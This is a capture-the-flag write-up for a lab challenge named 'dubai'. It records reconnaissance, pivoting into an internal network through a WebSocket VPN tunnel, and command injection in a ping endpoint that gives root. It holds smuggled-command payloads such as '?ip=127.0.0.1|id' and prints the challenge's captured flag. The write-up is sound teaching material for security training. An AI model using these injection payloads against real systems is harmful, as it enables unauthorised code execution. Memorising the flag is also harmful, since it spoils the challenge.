# UAE CTF Challenge — "dubai" (user flag)

## Flag
```
flag_b487c299_d96d_47d3_91fb_cfd39dbf0c9b
```
Found at: `/home/local.txt` on 10.0.0.8 (internal host)

## Attack Chain

### 1. External reconnaissance (10.8.0.100)
- Port 21: vsFTPd 3.0.5 (no anonymous, no brute-force hit)
- Port 22: OpenSSH 8.9p1 Ubuntu
- Port 8088: Go HTTP server — only endpoint: `/link`

### 2. WebSocket VPN discovery
- `/link` with plain HTTP returns: "Failed to assign the X-Username header"
- `/link?username=X` with WebSocket upgrade → succeeds for ANY username
- Welcome message: `{"Message":"Welcome to WSVPN: Host Details on http://10.0.0.8"}`
- **Key insight**: The WebSocket is an IP-over-WebSocket tunnel — raw IP packets sent as binary frames are routed to the 10.0.0.0/24 internal network

### 3. Internal host enumeration (10.0.0.8)
- ICMP ping confirms host alive
- Port scan through tunnel: only port **8080** open (Werkzeug/Python 3.12.6)
- Welcome message said "http://10.0.0.8" (port 80) which is misleading — actual port is 8080

### 4. Internal web app (10.0.0.8:8080)
- Requires `X-Username` header (any value works, without it → 403)
- `GET /` → "Welcome To The Administrator Page"
- `GET /api` → `{"message":"This is an API used to check the local machine availability"}`
- `GET /admin` → 400 "No IP address provided!"
- `GET /admin?ip=127.0.0.1` → executes `ping -c 2 <ip>`

### 5. Command injection (RCE as root)
- `GET /admin?ip=127.0.0.1|id` → `uid=0(root) gid=0(root)`
- Semicolon (`;`), pipe (`|`), `&&`, newline all work
- `cat /home/local.txt` → flag

## Technical notes
- VPN tunnel has MTU issues — TCP MSS must be clamped to 1300 via `setsockopt(IPPROTO_TCP, TCP_MAXSEG, 1300)`
- WebSocket tunnel splits large IP packets across multiple WS frames (IP total_len > WS frame size) — reassembly required
- The internal host runs Alpine Linux (BusyBox ping output format)
- Running as root in a Docker container
